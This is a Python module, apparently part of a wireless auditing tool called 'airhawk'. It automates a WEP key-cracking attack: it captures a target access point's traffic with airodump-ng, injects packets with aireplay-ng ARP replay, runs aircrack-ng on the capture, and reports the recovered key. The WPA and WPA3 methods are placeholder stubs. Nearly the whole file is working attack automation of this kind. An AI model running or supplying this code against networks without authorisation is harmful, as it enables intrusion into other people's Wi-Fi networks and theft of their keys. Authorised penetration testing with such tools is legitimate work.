import datetime
import subprocess
import threading
import time
from pathlib import Path

from airhawk.schemas import NotifyFunc


class Sniffing_protocols:
    capture: subprocess.Popen[bytes] | None = None
    arp_replay: subprocess.Popen[bytes] | None = None
    aircrack: subprocess.Popen[str] | None = None

    def __init__(self, prefix: Path, notify: NotifyFunc):

        (prefix / "packets").mkdir(
            parents=True, exist_ok=True
        )  # Create folder if dont exist
        self.prefix = prefix / "packets"
        self.notify = notify

    def _get_current_time(self) -> str:
        return "_".join(str(datetime.datetime.now()).split())[:-7]

    def _find_captured_file(self, since: float):
        for _, _, files in self.prefix.walk():
            if len(files) == 0:
                return
            latest_file = self.prefix / files.pop()
            if latest_file.stat().st_mtime < since:
                return None
            return latest_file

    def _capture(self, bssid: str, channel: str, capture_prefix: str, iface: str):
        if self.capture and self.capture.poll() is None:
            self.capture.terminate()
        self.capture = subprocess.Popen(
            [
                "airodump-ng",
                "--bssid",
                bssid,
                "--channel",
                channel,
                "--write",
                capture_prefix,
                iface,
            ]
        )

    def WEP(self, iface: str, bssid: str, channel: str):
        thread = threading.Thread(
            target=self._wep_worker, args=[iface, bssid, channel], daemon=True
        )
        thread.start()

    def _wep_worker(self, iface: str, bssid: str, channel: str):
        since = time.time() - 1
        deadline = time.time() + 15
        crack_timeout = 30
        capture_prefix = str(self.prefix / ("WEP_" + self._get_current_time()))
        self._capture(bssid, channel, capture_prefix, iface)
        self.arp_replay = subprocess.Popen(
            ["aireplay-ng", "--arpreplay", "-b", bssid, iface],
            stdout=subprocess.PIPE,
        )
        assert self.arp_replay.stdout is not None
        arp_started = False
        while time.time() < deadline:
            line = self.arp_replay.stdout.readline().decode(errors="ignore")
            if "got" in line.lower() and "arp" in line.lower():
                arp_started = True
                break
            if self.arp_replay.poll() is not None:
                break
            time.sleep(0.5)
        if not arp_started:
            self.notify(message="No ARP packets captured", severity="error")
            self.arp_replay.terminate()
            return

        file: Path | None = None
        while time.time() < deadline:
            file = self._find_captured_file(since)
            if file:
                break
            time.sleep(2)
        if not file:
            self.notify(message="Cannot find capture file", severity="error")
            return
        self.aircrack = subprocess.Popen(
            ["aircrack-ng", str(file)], stdout=subprocess.PIPE, text=True
        )
        try:
            stdout, _ = self.aircrack.communicate(timeout=crack_timeout)
        except subprocess.TimeoutExpired:
            self.aircrack.terminate()
            self.notify(message="Aircrack timed out", severity="error")
            return
        if "KEY FOUND!" in stdout:
            key = stdout.split("KEY FOUND! [")[1].split("]")[0].strip()
            self.notify(message=f"Key found: {key}", severity="information")
        else:
            self.notify(message="Key not found", severity="warning")

    def WPA(self):
        self.notify("WPA1 and WPA2 is not implemented yet", severity="error")

    def WPA3(self):
        self.notify("WPA3 is not implemented yet", severity="error")

    def stop(self):
        for proc in [self.capture, self.arp_replay, self.aircrack]:
            if proc and proc.poll() is None:
                proc.terminate()
